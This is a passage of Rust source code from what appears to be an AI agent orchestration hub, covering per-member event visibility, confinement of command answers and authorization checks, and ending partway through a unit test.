            Body::LocalTaskBoardChanged(e) => self.projects.contains(&pq(node, &e.project_id)),
            // ADR-0155 (t-2125 slice 2b-2b): a node-local board's team goes where its board goes.
            // The writer the statement names: the producer for a node's own (the session checks it), the board's for the hub's. The
            // hub's shared board names none: its team goes where that board goes (a window that opted in, a project held somewhere).
            Body::TeamChanged(e) if e.local_board_node_id.is_empty() => {
                node == crate::ca::RESERVED_HUB_ID
                    && self.shared_boards
                    && self.has_shared_project(&e.project_id)
            }
            Body::TeamChanged(e) => self
                .projects
                .contains(&pq(&e.local_board_node_id, &e.project_id)),
            // t-3741: only the hub records a person's Team chat message ([`crate::projection`] refuses a node's). A post to everyone goes
            // to whoever holds its project on some machine; one to an agent only to whoever sees that agent.
            Body::PersonMessagePosted(e) => {
                node == crate::ca::RESERVED_HUB_ID && self.sees_person_message(e)
            }
            // ADR-0192: the owner's message to every agent crosses projects: the unscoped owner's windows only, never a scoped one.
            Body::BroadcastPosted(_) => false,
            Body::WorkspaceStatusChanged(e) => {
                self.granted(self.workspaces.get(&q(&e.workspace_id)))
            }
            // ADR-0173: as the workspace's other events, the owner's and the project's members' (its paths are the folder's names).
            Body::WorkspaceHeldChanged(e) => self.held_seen(&q(&e.workspace_id)),
            Body::WorkspaceRegistered(e) => {
                let p = pq(node, &e.project_id);
                self.workspaces.insert(q(&e.workspace_id), p.clone());
                self.add_folder(
                    format!("workspace:{}", q(&e.workspace_id)),
                    node,
                    &e.project_id,
                    workspace_root(e),
                );
                self.projects.contains(&p)
            }
            Body::AgentWorkspaceBound(e) => self.granted(self.workspaces.get(&q(&e.workspace_id))),

            Body::NodeOnline(e) => {
                self.forget_pauses(node);
                self.node_visible(&e.node_id)
            }
            Body::NodeOffline(e) => self.node_visible(&e.node_id),
            Body::NodeLink(e) => self.node_visible(&e.node_id),
            Body::NodeCapabilitiesChanged(e) => self.node_visible(&e.node_id),
            Body::NodeForgotten(e) => {
                self.forget_pauses(&e.node_id);
                self.node_visible(&e.node_id)
            }
            // ADR-0073 Amendment A: a machine's display name is seen by whoever sees the machine.
            Body::NodeRenamed(e) => self.node_visible(&e.node_id),
            Body::NodeResources(e) => self.node_visible(&e.node_id),
            // ADR-0091 (privacy): a plan limit is the whole machine's use, not a project's. A member of one shared project must not see
            // the owner's plan usage, so a scope (a member's window) never gets it; only an unscoped window does.
            Body::AgentQuotaObserved(_) => false,
            Body::NodeTrustedDevices(_) => self.node_visible(node),
            // A node speaks for itself only: the project is placed on the producer, whatever `node_id` the event names.
            Body::CheckoutDiscovered(e) => {
                let p = pq(node, &e.project_id);
                self.checkouts.insert(q(&e.checkout_id), p.clone());
                self.add_folder(
                    format!("checkout:{}", q(&e.checkout_id)),
                    node,
                    &e.project_id,
                    &e.path,
                );
                self.projects.contains(&p)
            }
            Body::WorktreeCreated(e) => {
                let p = self.checkouts.get(&q(&e.checkout_id)).cloned();
                if let Some(p) = &p {
                    self.worktrees.insert(q(&e.worktree_id), p.clone());
                } else {
                    self.worktrees.remove(&q(&e.worktree_id));
                }
                self.granted(p.as_ref())
            }
            Body::WorktreeRemoved(e) => {
                let p = self.worktrees.remove(&q(&e.worktree_id));
                self.granted(p.as_ref())
            }
            Body::GitStatusChanged(e) => self.granted(self.worktrees.get(&q(&e.worktree_id))),
            Body::FilesChanged(e) => self.granted(self.worktrees.get(&q(&e.worktree_id))),
            // ADR-0088 Amendment A point 7: a member sees the forwards their own device opened (the connection checks the creator);
            // a suggestion of an agent in their projects may reach them, and the connection lets it through only to the person who
            // started that agent.
            Body::PreviewChanged(_) => true,
            Body::PreviewSuggested(e) => self.granted(self.agents.get(&q(&e.agent_id))),
            // ADR-0088 Amendment B: its withdrawal goes where the suggestion went.
            Body::PreviewSuggestionGone(e) => self.granted(self.agents.get(&q(&e.agent_id))),
            // ADR-0196: as a suggestion: of an agent in the person's projects, and the connection lets it through only to the person who
            // started that agent.
            Body::OpenUrlOffered(e) => self.granted(self.agents.get(&q(&e.agent_id))),
            Body::BrowserSeen(e) => self.granted(self.agents.get(&q(&e.agent_id))),
            Body::BrowserGone(e) => self.granted(self.agents.get(&q(&e.agent_id))),
            Body::AgentStarted(e) => {
                let p = pq(node, &e.project_id);
                self.agents.insert(q(&e.agent_id), p.clone());
                self.projects.contains(&p)
            }
            // ADR-0060: the agent may be one the hub never saw start (its store was reset), so it teaches the project too.
            Body::AgentInterrupted(e) => {
                let p = self
                    .agents
                    .entry(q(&e.agent_id))
                    .or_insert_with(|| pq(node, &e.project_id))
                    .clone();
                self.projects.contains(&p)
            }
            Body::AgentStateChanged(e) => self.granted(self.agents.get(&q(&e.agent_id))),
            // ADR-0147 Amendment A point 4: exactly where the agent's state goes. The count may include items from senders this window
            // cannot see; it never says who or what (that stays behind `MessagePosted`'s own scope).
            Body::AgentUnreadChanged(e) => self.granted(self.agents.get(&q(&e.agent_id))),
            // ADR-0175 decision 6: as the agent's unread count, whoever sees the agent.
            Body::AgentReachChanged(e) => self.granted(self.agents.get(&q(&e.agent_id))),
            Body::AgentSessionReported(e) => self.granted(self.agents.get(&q(&e.agent_id))),
            Body::AgentUsageReported(e) => self.granted(self.agents.get(&q(&e.agent_id))),
            // ADR-0197: an agent's resources and its jobs, as the agent: whoever sees it.
            Body::AgentResources(e) => self.granted(self.agents.get(&q(&e.agent_id))),
            Body::JobChanged(e) => self.granted(self.agents.get(&q(&e.agent_id))),
            Body::AgentSessionOptions(e) => self.granted(self.agents.get(&q(&e.agent_id))),
            // ADR-0090
            Body::AgentSessionConfig(e) => self.granted(self.agents.get(&q(&e.agent_id))),
            Body::AgentCommands(e) => self.granted(self.agents.get(&q(&e.agent_id))),
            // ADR-0101
            Body::AgentAlwaysAllowed(e) => self.granted(self.agents.get(&q(&e.agent_id))),
            // ADR-0094
            Body::AgentRunsInside(e) => self.granted(self.agents.get(&q(&e.agent_id))),
            Body::AgentExited(e) => self.granted(self.agents.get(&q(&e.agent_id))),
            Body::AgentStartRefused(e) => self.granted(self.agents.get(&q(&e.agent_id))),
            // Made by the hub, which names the agent by its hub-wide key already (ADR-0053).
            Body::AgentForgotten(e) => self.granted(self.agents.get(&e.agent_id)),
            Body::TerminalOpened(e) => {
                let p = self.agents.get(&q(&e.agent_id)).cloned();
                if let Some(p) = &p {
                    self.terminals.insert(q(&e.terminal_id), p.clone());
                } else {
                    self.terminals.remove(&q(&e.terminal_id));
                }
                self.granted(p.as_ref())
            }
            Body::TerminalTitleChanged(e) => self.granted(self.terminals.get(&q(&e.terminal_id))),
            Body::TerminalClosed(e) => {
                let p = self.terminals.remove(&q(&e.terminal_id));
                self.granted(p.as_ref())
            }
            Body::ApprovalRequested(e) => {
                let p = self.agents.get(&q(&e.agent_id)).cloned();
                if let Some(p) = &p {
                    self.approvals.insert(q(&e.approval_id), p.clone());
                } else {
                    self.approvals.remove(&q(&e.approval_id));
                }
                self.granted(p.as_ref())
            }
            Body::ApprovalResolved(e) => {
                let p = self.approvals.remove(&q(&e.approval_id));
                self.granted(p.as_ref())
            }
            // Mesh events name hub-wide agent keys when the hub wrote them, local ones when a node did.
            Body::MessagePosted(e) => self.agent_visible(node, &e.from_agent_id),
            Body::HandoffCreated(e) => {
                self.agent_visible(node, &e.from_agent_id)
                    && self.agent_visible(node, &e.to_agent_id)
            }
            Body::LeaseGranted(e) => self.agent_visible(node, &e.agent_id),
            Body::LeaseReleased(e) => self.agent_visible(node, &e.agent_id),
            // ADR-0049 Amendment B addendum (t-945): a window that opted in gets these of the projects it holds somewhere, projected
            // at its boundary (`project_board_event`); any other window none (scoped reads go through TaskRead or TaskReviewRead).
            Body::TaskChanged(_)
            | Body::TaskReviewChanged(_)
            | Body::TaskReviewEnabled(_)
            | Body::TaskReviewDisabled(_)
            | Body::TaskParentLinked(_)
            | Body::TaskAnchorChanged(_)
            | Body::TaskFieldsChanged(_) => self.board_admitted(node, body),
            Body::ProjectNoticesChanged(e) => {
                self.member_notice_hints
                    && self.shared_boards
                    && node == crate::ca::RESERVED_HUB_ID
                    && self.has_shared_project(&e.project_id)
            }
            // The rest of the board stays the owner's: a legacy row's retirement, handoff deliveries and history.
            Body::LegacyTaskRetired(_)
            | Body::TaskHandoffDeliveryChanged(_)
            | Body::TaskHistoryRecorded(_)
            // ADR-0156 slice 3 (t-3205 schema step): the owner's until the hub board's build step (S8) decides scoped windows.
            | Body::TaskCheckpointChanged(_)
            | Body::GithubStateReported(_)
            | Body::GithubDeliveryObserved(_)
            // ADR-0131: the board's pickup facts name a node, an agent and a run; the owner's, as the rest of the board.
            | Body::TaskPickupEligible(_)
            | Body::TaskPickedUp(_) => false,
            // ADR-0156 slice 1: a machine's plan on its owner's routes; the owner's unscoped windows only until slice 2's project view.
            Body::QuotaRouteObserved(_) => false,
            // ADR-0041 Amendment C (t-3922): to every window that sees the machine; its reason to the owner's full window only
            // (`redact_account`).
            Body::NodeTyping(_) => self.node_visible(node),
            // ADR-0210: cut to what this window sees where it is sent ([`Self::cut_pause_event`]).
            Body::AgentsPauseChanged(p) => {
                let key = qualified(node, &p.pause_id);
                let seen = self.cut_pause(node, p).is_some();
                if crate::projection::pauses::over(p) {
                    self.pauses.remove(&key);
                    return self.shown_pauses.remove(&key) || seen;
                }
                self.note_pause(node, p);
                if seen {
                    self.shown_pauses.insert(key.clone());
                }
                self.shown_pauses.contains(&key)
            }
            // t-13685, ADR-0032: the owner's full window only.
            Body::StandbyReadyChanged(_) | Body::SshTunnelChanged(_) => false,
            // t-12005: as the job's agent.
            Body::JobResources(e) => self.agent_visible(node, &e.agent_id),
            // ADR-0130 Amendment B: never through the log; the hub hands it to the recipient's own connections only.
            Body::PersonalNoticesChanged(_) => false,
            // ADR-0122: shared items are the owner's (they reach every agent on every machine).
            Body::ShareItemChanged(_) | Body::ShareItemRefused(_) => false,
            // ADR-0142 item 9: installing a program on a machine is the owner's.
            Body::AgentInstallFinished(_) => false,
            // ADR-0166 item 3: running an agent's own updater on a machine is the owner's.
            Body::AgentSelfUpdateFinished(_) => false,
            // ADR-0171 decision 5 (t-5890 step 3): a clone's outcome, to whoever holds the project its folder is in (the member who
            // asked for it among them); its progress lines go to the asking window session only (`clone_watch`).
            Body::RepoCloneFinished(e) => self.granted_folder(node, &e.path).is_some(),
            // ADR-0169 (t-6005): a board's flow goes where its board goes (`LocalTaskBoardChanged`, `TeamChanged`): a node's own to whoever
            // holds that project on it, the hub's shared board's to a window that opted in. Its statement and actor are cut on the way
            // ([`redact_account`]): they carry the owner's signature.
            Body::FlowChanged(e) if node == crate::ca::RESERVED_HUB_ID => {
                self.shared_boards && self.has_shared_project(&e.project_id)
            }
            Body::FlowChanged(e) => self.projects.contains(&pq(node, &e.project_id)),
            // ADR-0176: a flow's use goes exactly where its flow's change goes; it carries no statement or actor to cut.
            Body::FlowUseChanged(e) if node == crate::ca::RESERVED_HUB_ID => {
                self.shared_boards && self.has_shared_project(&e.project_id)
            }
            Body::FlowUseChanged(e) => self.projects.contains(&pq(node, &e.project_id)),
            // ADR-0169 Amendment B (t-6526): a flow's message to the person is the hub's to read; the person gets it in their notices
            // (`PersonalNoticesPageResult.flow_messages`), from the statement they signed, never as this event.
            Body::FlowPersonMessage(_) => false,
            // ADR-0174 decision 3: a machine refusing the hub's team is the owner's to fix; a member's or scoped window never gets it.
            Body::TeamStatementRefused(_) => false,
            // ADR-0155 Amendment B (t-10723): a carried give that waits for a grant is the owner's to allow; never a member's window.
            Body::TeamGiveRefused(_) => false,
            // ADR-0157 Amendment B: forgetting a machine's folder is the owner's; its path is not a member's to learn (a scoped window
            // drops the folder at its next snapshot).
            Body::KnownFolderForgotten(_) => false,
            // t-606: signing an agent in acts for the machine's account: the owner's only, never a member's, even of the project.
            Body::AgentSignInRequired(_) | Body::AgentSignInEnded(_) => false,
            // ADR-0019 Amendment A: updating a machine's program is the owner's.
            Body::NodeUpdateProgress(_) => false,
            // ADR-0086 step 2: the hub record's addresses are the owner's to see.
            Body::HubRecordPublished(_) => false,
            // ADR-0086 Amendment B: which machine may take over the hub is the owner's.
            Body::StandbyGrantChanged(_) => false,
            // ADR-0086 step 4 (t-947 4d-4): how the standby machine follows is the owner's, as its grant is.
            Body::StandbyFollowingChanged(_) => false,
            // ADR-0095: a dispatch is about one agent of the producer; it is theirs when that agent is.
            Body::TaskDispatched(e) => self.granted(self.agents.get(&q(&e.agent_id))),
        }
    }

    /// ADR-0049 Amendment A: may this member see the machine's answer to a folder listing or a folder's details (the commands
    /// [`Self::answers_confined`] names)? The machine answers with the folder it really opened, links followed, so a link inside the
    /// project that leads out of it is refused here (false: the caller sends `auth.forbidden` instead). A listing whose way up leads
    /// out of the project keeps no way up. A refusal from the machine passes; an answer of any other kind is no folder of theirs.
    /// t-3777: a machine's grant list is confined too, to the grants the member's own devices (`signers`) signed; without them it
    /// is refused.
    pub fn confine_answer(
        &self,
        node: &str,
        resp: &mut v1::CommandResponse,
        signers: Option<&BTreeSet<String>>,
    ) -> bool {
        use v1::command_ok::Result as Ok_;
        use v1::command_response::Result as R;
        match &mut resp.result {
            Some(R::Ok(v1::CommandOk {
                result: Some(Ok_::DirectoryEntries(e)),
            })) => {
                if self.granted_folder(node, &e.path).is_none() {
                    return false;
                }
                if self.granted_folder(node, &e.parent).is_none() {
                    e.parent.clear();
                }
                true
            }
            Some(R::Ok(v1::CommandOk {
                result: Some(Ok_::DirectoryInfo(i)),
            })) => self.granted_folder(node, &i.path).is_some(),
            // t-3777: a machine's grants, only those the member signed for their own projects and their agents.
            Some(R::Ok(v1::CommandOk {
                result: Some(Ok_::GrantList(l)),
            })) => signers.is_some_and(|signers| {
                self.confine_grants(node, l, signers);
                true
            }),
            // ADR-0163: only the owner gets the claim revision. The answer names no project, so the caller
            // checks the read's project again when the answer arrives (Confined::still_held).
            Some(R::Ok(v1::CommandOk {
                result: Some(Ok_::TaskRead(r)),
            })) => {
                r.claim_revision = 0;
                for entry in &mut r.history {
                    use v1::TaskHistoryKind as Kind;
                    // The machine records steps and reopens under a synthetic flow name. Keep their
                    // explanations, but hide notes tied to people or agents and all checkpoint and transfer text.
                    let flow_event = matches!(entry.kind(), Kind::FlowStep | Kind::Reopened)
                        && entry
                            .actor_agent_id
                            .strip_prefix("flow:")
                            .is_some_and(agora_core::flow::name_ok);
                    if matches!(entry.kind(), Kind::Checkpoint | Kind::Transferred)
                        || !entry.actor_user_id.is_empty()
                        || !entry.assignee_agent_id.is_empty()
                        || (!entry.actor_agent_id.is_empty() && !flow_event)
                    {
                        entry.text.clear();
                    }
                    entry.actor_user_id.clear();
                    entry.actor_agent_id.clear();
                    entry.assignee_agent_id.clear();
                }
                true
            }
            // ADR-0210: only the agents the person sees; a helper on another machine only where they see that agent too.
            Some(R::Ok(v1::CommandOk {
                result: Some(Ok_::AgentsPausePreview(p)),
            })) => {
                p.rows.retain(|r| self.agent_visible(node, &r.agent_id));
                for r in &mut p.rows {
                    r.helpers_elsewhere
                        .retain(|key| self.granted(self.agents.get(key)));
                }
                true
            }
            Some(R::Ok(v1::CommandOk {
                result: Some(Ok_::AgentsPause(p)),
            })) => match self.cut_pause(node, p) {
                Some(shown) => {
                    *p = shown;
                    true
                }
                None => false,
            },
            Some(R::Err(_)) => true,
            _ => false,
        }
    }

    /// The commands whose answer a member gets only through [`Self::confine_answer`].
    pub fn answers_confined(command: &C) -> bool {
        matches!(
            command,
            C::DirectoryList(_)
                | C::DirectoryInspect(_)
                | C::GrantList(_)
                | C::TaskRead(_)
                | C::JobTailRead(_)
                | C::AgentsPausePreview(_)
                | C::AgentsPause(_)
                | C::AgentsPauseChange(_)
                | C::AgentsResume(_)
        )
    }

    /// t-3777 (ADR-0049): is a grant's scope on `node` one the person holds? A project of theirs there (folded as the
    /// machine folds it, ADR-0115) or an agent in one. The whole machine (`node`), an empty id or any other kind of scope is not.
    fn grant_scope_held(&self, node: &str, scope: &str) -> bool {
        match scope.split_once(':') {
            Some(("project", p)) if !p.is_empty() => self.projects.contains(&pq(node, p)),
            Some(("agent", a)) if !a.is_empty() => {
                self.granted(self.agents.get(&qualified(node, a)))
            }
            _ => false,
        }
    }

    /// t-3777: what a member sees of a machine's grants: the typing and command grants they signed, with a device of theirs
    /// (`signers`), for their own projects and agents. A grant the owner or another member signed for the same project is theirs, not
    /// this member's. A helper's grant (ADR-0057, with a kind and a folder) is the owner's answer to an agent's ask, and a standing
    /// grant for another machine's starts (ADR-0119) concerns the whole machine: neither is shown. Nor is a start grant (ADR-0170,
    /// t-5861 step 3): the owner's, for the whole machine, with its signature.
    fn confine_grants(&self, node: &str, l: &mut v1::GrantListResult, signers: &BTreeSet<String>) {
        l.grants.retain(|g| self.grant_theirs(node, g, signers));
        l.remote_grants.clear();
        l.start_grants.clear();
    }

    /// t-3777: a typing or command grant (no helper's kind) one of the member's devices signed, for a scope they hold.
    fn grant_theirs(&self, node: &str, g: &v1::GrantInfo, signers: &BTreeSet<String>) -> bool {
        g.kind.is_empty()
            && signers.contains(&g.signer_device_id)
            && self.grant_scope_held(node, &g.scope)
    }

    /// t-3777: may a member end grant `id` on `node`, judged on that machine's own list of its grants (the machine ends a grant by its
    /// id alone)? Only when the list has exactly one grant of that id, of the member's, and nothing else of that id: ending an id
    /// also ends a helper's or a remote grant of the same id, which is never the member's. Theirs: signed with one of their devices
    /// (`signers`) for a scope they hold.
    pub fn may_revoke(
        &self,
        node: &str,
        list: &v1::GrantListResult,
        id: &str,
        signers: &BTreeSet<String>,
    ) -> bool {
        if id.is_empty()
            || list.remote_grants.iter().any(|r| r.grant_id == id)
            || list
                .start_grants
                .iter()
                .any(|s| s.grant.as_ref().is_some_and(|g| g.grant_id == id))
        {
            return false;
        }
        let mut same = list.grants.iter().filter(|g| g.grant_id == id);
        matches!((same.next(), same.next()), (Some(g), None) if self.grant_theirs(node, g, signers))
    }

    /// Whether an agent named by a mesh event is in a granted project. The hub writes hub-wide agent keys; a node writes the ids
    /// local to itself, which need qualifying with the producer before they can be looked up.
    fn agent_visible(&self, producer: &str, agent: &str) -> bool {
        let key = if producer == crate::ca::RESERVED_HUB_ID {
            agent.to_string()
        } else {
            qualified(producer, agent)
        };
        self.granted(self.agents.get(&key))
    }

    /// ADR-0161: whether the agent with this hub-wide key (`<node>/<agent>`) is one whose state this person is sent: its activity line
    /// goes exactly where its `AgentStateChanged` goes. Read only: it learns nothing. An agent it has not met yet (the window has not
    /// read its `AgentStarted`) is [`crate::activity::Sees::NotMetYet`]: the feed looks at its line again.
    pub(crate) fn sees_agent(&self, key: &str) -> crate::activity::Sees {
        match self.agents.get(key) {
            None => crate::activity::Sees::NotMetYet,
            Some(p) if self.projects.contains(p) => crate::activity::Sees::Yes,
            Some(_) => crate::activity::Sees::No,
        }
    }

    /// A shared board is readable with a grant for its project on any machine.
    pub(crate) fn has_shared_project(&self, project: &str) -> bool {
        let project = agora_core::fold_project_id(project);
        self.projects
            .iter()
            .any(|grant| split_key(grant).is_some_and(|(_, p)| p == project))
    }

    /// ADR-0156 slice 2 (t-2155): whether the person holds `project` on `node` (what a member's `TaskDispatch` to an agent there needs).
    pub(crate) fn holds_project_on(&self, node: &str, project: &str) -> bool {
        self.projects.contains(&pq(node, project))
    }

    pub(crate) fn shared_agent_visible(&self, agent: &str, project: &str) -> bool {
        split_key(agent).is_some_and(|(node, _)| self.projects.contains(&pq(node, project)))
    }

    /// t-3741: whether this person is shown a person's Team chat message: one to everyone when they hold its project on some machine,
    /// one to an agent when they see that agent (it runs where they hold the project). The same rule live and in a snapshot.
    pub(crate) fn sees_person_message(&self, e: &v1::PersonMessagePosted) -> bool {
        if e.to_agent_id.is_empty() {
            self.has_shared_project(&e.project_id)
        } else {
            self.shared_agent_visible(&e.to_agent_id, &e.project_id)
        }
    }

    /// t-3741: whether this person may write to the agent with the hub-wide key `agent` in Team chat: the `TaskDispatch` rule (ADR-0049
    /// Amendment B, decision 3), an agent of `project` on a machine where they hold `project`.
    pub(crate) fn may_write_to(&self, agent: &str, project: &str) -> bool {
        split_key(agent).is_some_and(|(node, _)| {
            let held = pq(node, project);
            self.projects.contains(&held) && self.agents.get(agent) == Some(&held)
        })
    }

    /// May this person send `command` to `node`? Only commands that name something in a granted project are allowed.
    pub fn command_allowed(&self, node: &str, command: &C) -> bool {
        let q = |id: &str| qualified(node, id);
        match command {
            // An existing worktree to start in must be the person's too (a node refuses this today; the check is here for when it does not).
            C::WorkspaceQuery(c) => self.granted(self.workspaces.get(&q(&c.workspace_id))),
            C::AgentStart(c) => {
                self.projects.contains(&pq(node, &c.project_id))
                    && (c.worktree_id.is_empty()
                        || self.granted(self.worktrees.get(&q(&c.worktree_id))))
            }
            C::AgentStop(c) => self.granted(self.agents.get(&q(&c.agent_id))),
            C::AgentResume(c) => self.granted(self.agents.get(&q(&c.agent_id))),
            // ADR-0210 section 8: the agents of a project of theirs on this machine, never the whole machine; the machine checks their
            // device's signature and its limits. A change goes to a pause of such a project.
            C::AgentsPausePreview(c) => self.projects.contains(&pq(node, &c.project_id)),
            C::AgentsPause(c) => {
                !c.save_setting && self.projects.contains(&pq(node, &c.project_id))
            }
            C::AgentsPauseChange(c) => self.granted(self.pauses.get(&q(&c.pause_id))),
            C::AgentsResume(c) => self.projects.contains(&pq(node, &c.project_id)),
            // ADR-0053: named by the hub-wide key, so it is not qualified again.
            C::AgentForget(c) => self.granted(self.agents.get(&c.agent_id)),
            C::AgentPrompt(c) => self.granted(self.agents.get(&q(&c.agent_id))),
            C::AgentAttach(c) => self.granted(self.agents.get(&q(&c.agent_id))),
            // The wire carries no project. The hub resolves the job from its current view and
            // checks its project before sending and again on reply (server/commands.rs).
            C::JobTailRead(c) => c.node_id == node && self.node_visible(node),
            C::AgentSetMode(c) => self.granted(self.agents.get(&q(&c.agent_id))),
            C::AgentSetModel(c) => self.granted(self.agents.get(&q(&c.agent_id))),
            // ADR-0090
            C::AgentSetConfig(c) => self.granted(self.agents.get(&q(&c.agent_id))),
            C::AgentCancelTurn(c) => self.granted(self.agents.get(&q(&c.agent_id))),
            C::ChatSubscribe(c) => self.granted(self.agents.get(&q(&c.agent_id))),
            C::ChatHistory(c) => self.granted(self.agents.get(&q(&c.agent_id))),
            // ADR-0199 Amendment C: whoever may read the conversation may see its pictures.
            C::AgentImageRead(c) => self.granted(self.agents.get(&q(&c.agent_id))),
            C::ChatEarlierHistory(c) => self.granted(self.agents.get(&q(&c.agent_id))),
            // ADR-0150: whoever may watch the agent may read its last reply.
            C::AgentLastReply(c) => self.granted(self.agents.get(&q(&c.agent_id))),
            C::TaskAnchorConversationRead(c) => self.granted(self.agents.get(&q(&c.agent_id))),
            // ADR-0163 (t-6381): a card on a machine's own board, for a person who holds the project on that machine.
            C::TaskRead(c) if !node.is_empty() => self.projects.contains(&pq(node, &c.project_id)),
            C::TaskRead(c) => self.has_shared_project(&c.project_id),
            C::TaskReviewRead(c) => self.has_shared_project(&c.project_id),
            C::ProjectNoticesPage(c) => self.has_shared_project(&c.project_id),
            // ADR-0156 slice 2: a project's quota view and its route advice, for a person who holds the project on some machine.
            C::ProjectQuotaViewGet(c) => self.has_shared_project(&c.project_id),
            C::TaskRouteAdviceGet(c) => {
                if c.board_node_id.is_empty() {
                    self.has_shared_project(&c.project_id)
                } else {
                    self.holds_project_on(&c.board_node_id, &c.project_id)
                }
            }
            // t-3741: a Team chat post, for a person who holds the project on some machine; each recipient must pass the `TaskDispatch`
            // rule ([`Self::may_write_to`]), checked where the hub hands it on.
            C::TeamChatPost(c) => self.has_shared_project(&c.project_id),
            C::LocalTaskReviewRead(c) => self.projects.contains(&pq(node, &c.project_id)),
            C::LocalTaskReviewDecide(_) => false,
            C::TerminalInput(c) => self.granted(self.terminals.get(&q(&c.terminal_id))),
            C::TerminalResize(c) => self.granted(self.terminals.get(&q(&c.terminal_id))),
            C::TerminalSubscribe(c) => self.granted(
                self.terminals
                    .get(&q(&c.terminal_id))
                    .or_else(|| self.agent_of_closed_terminal(node, &c.terminal_id)),
            ),
            C::FilesList(c) => self.granted(self.worktrees.get(&q(&c.worktree_id))),
            C::FilesRead(c) => self.granted(self.worktrees.get(&q(&c.worktree_id))),
            C::FilesWrite(c) => self.granted(self.worktrees.get(&q(&c.worktree_id))),
            C::FilesWatch(c) => self.granted(self.worktrees.get(&q(&c.worktree_id))),
            C::GitDiff(c) => self.granted(self.worktrees.get(&q(&c.worktree_id))),
            C::GitStatus(c) => self.granted(self.worktrees.get(&q(&c.worktree_id))),
            C::GitLog(c) => self.granted(self.worktrees.get(&q(&c.worktree_id))),
            C::WorktreeCreate(c) => self.granted(self.checkouts.get(&q(&c.checkout_id))),
            C::WorktreeRemove(c) => self.granted(self.worktrees.get(&q(&c.worktree_id))),
            C::ApprovalResolve(c) => self.granted(self.approvals.get(&q(&c.approval_id))),
            C::TaskUpdate(c) => self.projects.contains(&pq(node, &c.project_id)),
            // ADR-0049 Amendment B: the agent must belong to this board's project on the target machine.
            C::TaskDispatch(c) => {
                let project = pq(node, &c.project_id);
                self.projects.contains(&project)
                    && self.agents.get(&q(&c.agent_id)) == Some(&project)
            }
            // What agents a machine can start is not private to a project, but only for machines the person works on.
            C::AgentKinds(_) => self.node_visible(node),
            // t-3777 (ADR-0049): a grant for a project of the person's on this machine, or an agent in one; the machine
            // holds the signer's device to its own limits too. Listing and ending go to a machine they work on: the list is confined
            // to the grants their own devices signed (`confine_answer`), and an end is sent only after the machine's list shows the
            // grant is theirs (`may_revoke`, server/commands.rs).
            C::GrantCreate(c) => self.grant_scope_held(node, &c.scope),
            C::GrantList(_) | C::GrantRevoke(_) => self.node_visible(node),
            // ADR-0113 decision 6: the community theme catalog belongs to no project; every signed-in person may read it (the hub
            // answers it itself and refuses one that names a machine).
            C::ThemeCatalogList(_) | C::ThemeCatalogGet(_) => true,
            // ADR-0049 Amendment A (#1049): folders of a project granted on this machine, and below them; never the home folder (an
            // empty path), a new project identity or a changed one (what a machine also refuses to a device limited to projects). The
            // machine answers with the folder it really opened, which `confine_answer` checks again.
            C::DirectoryList(c) => self.granted_folder(node, &c.path).is_some(),
            C::DirectoryInspect(c) => {
                !c.create_project_id && self.granted_folder(node, &c.path).is_some()
            }
            // ADR-0171 decision 5 (t-5890 step 3): a new folder or a clone goes into a folder of a project granted on this machine, or
            // one below it, as a listing is judged (never the home folder, a relative path, a `.` or `..` part). The new folder's
            // name is one plain part. The machine makes it only in the folder spelled as its real path (no link on the way, as a
            // start's), so a link inside the project that leads out of it is refused there; a device it limits to some projects is
            // judged again by the folder it has open (`grants::folder_action`, `clones`).
            C::FolderCreate(c) => {
                !c.name.is_empty()
                    && plain_name(&c.name)
                    && self.granted_folder(node, &c.parent).is_some()
            }
            C::RepoClone(c) => {
                (c.name.is_empty() || plain_name(&c.name))
                    && self.granted_folder(node, &c.parent).is_some()
            }
            // Only on a machine they work on; that their person asked for the clone is checked where it is sent (`CloneWatch::asked_by`).
            C::RepoCloneCancel(_) => self.node_visible(node),
            // A start names the project of its folder: the machine starts only in the exact real folder named (a path through a link
            // is refused there) and only when that folder is of the project named.
            // ADR-0134 decision 4: an account (or `none`) is the owner's to choose; sharing accounts with members is a decision of its own.
            // ADR-0154: so is an earlier conversation of the tool (its list, `AgentSessions`, is the owner's alone).
            C::AgentLaunch(c) => {
                !c.accept_identity_change
                    && c.account_id.is_empty()
                    && c.resume_session_id.is_empty()
                    && self.granted_folder(node, &c.path) == Some(pq(node, &c.project_id).as_str())
            }
            _ => false,
        }
    }
}

#[cfg(test)]
#[allow(clippy::unwrap_used, clippy::expect_used)]
mod tests {

    #[test]
    fn only_the_file_name_of_a_machines_binary_is_shown_to_anyone_but_the_owner() {
        // ADR-0069: any folder may hold the machine's user name, the one it is in too.
        for (path, shown) in [
            ("/home/eda/Downloads/agora", "agora"),
            ("/home/alice/agora", "agora"),
            ("/Users/alice/agora", "agora"),
            (r"C:\Users\alice\agora.exe", "agora.exe"),
            ("agora", "agora"),
            ("", ""),
            ("/opt//agora/", "agora"),
        ] {
            assert_eq!(super::short_binary(path), shown, "{path}");
        }
        let ev = |binary: &str| v1::Event {
            producer_id: "n1".into(),
            body: Some(Body::NodeOnline(v1::NodeOnline {
                node_id: "n1".into(),
                binary: binary.into(),
                ..Default::default()
            })),
            ..Default::default()
        };
        let shown = super::redact_startup(&ev("/home/eda/bin/agora"), false).unwrap();
        assert!(matches!(shown.body, Some(Body::NodeOnline(n)) if n.binary == "agora"));
        assert!(super::redact_startup(&ev(""), false).is_none());
    }

    /// ADR-0100 Amendment C: a member may ask for an ended agent's last screen exactly while they may see the agent, on a window that was
    /// open at the end and on one opened after it; never type into it or change its size, and never reach a terminal sign-in.
    #[test]
    fn an_ended_agents_screen_is_for_who_may_see_the_agent_now() {
        let start = |agent: &str, project: &str| {
            Body::AgentStarted(v1::AgentStarted {
                agent_id: agent.into(),
                project_id: project.into(),
                node_id: "n1".into(),
                ..Default::default()
            })
        };
        let opened = |agent: &str| {
            Body::TerminalOpened(v1::TerminalOpened {
                terminal_id: format!("t-{agent}"),
                agent_id: agent.into(),
                ..Default::default()
            })
        };
        let closed = |agent: &str| {
            Body::TerminalClosed(v1::TerminalClosed {
                terminal_id: format!("t-{agent}"),
            })
        };
        let watch = |agent: &str| {
            C::TerminalSubscribe(v1::TerminalSubscribe {
                terminal_id: format!("t-{agent}"),
                ..Default::default()
            })
        };
        let keys = |agent: &str| {
            C::TerminalInput(v1::TerminalInput {
                terminal_id: format!("t-{agent}"),
                ..Default::default()
            })
        };
        let size = |agent: &str| {
            C::TerminalResize(v1::TerminalResize {
                terminal_id: format!("t-{agent}"),
                ..Default::default()
            })
        };
        let mut view = View::default();
        let mut open = Scope::from_view(["n1/p".to_string()].into(), &view);
        for body in [
            start("mine", "p"),
            opened("mine"),
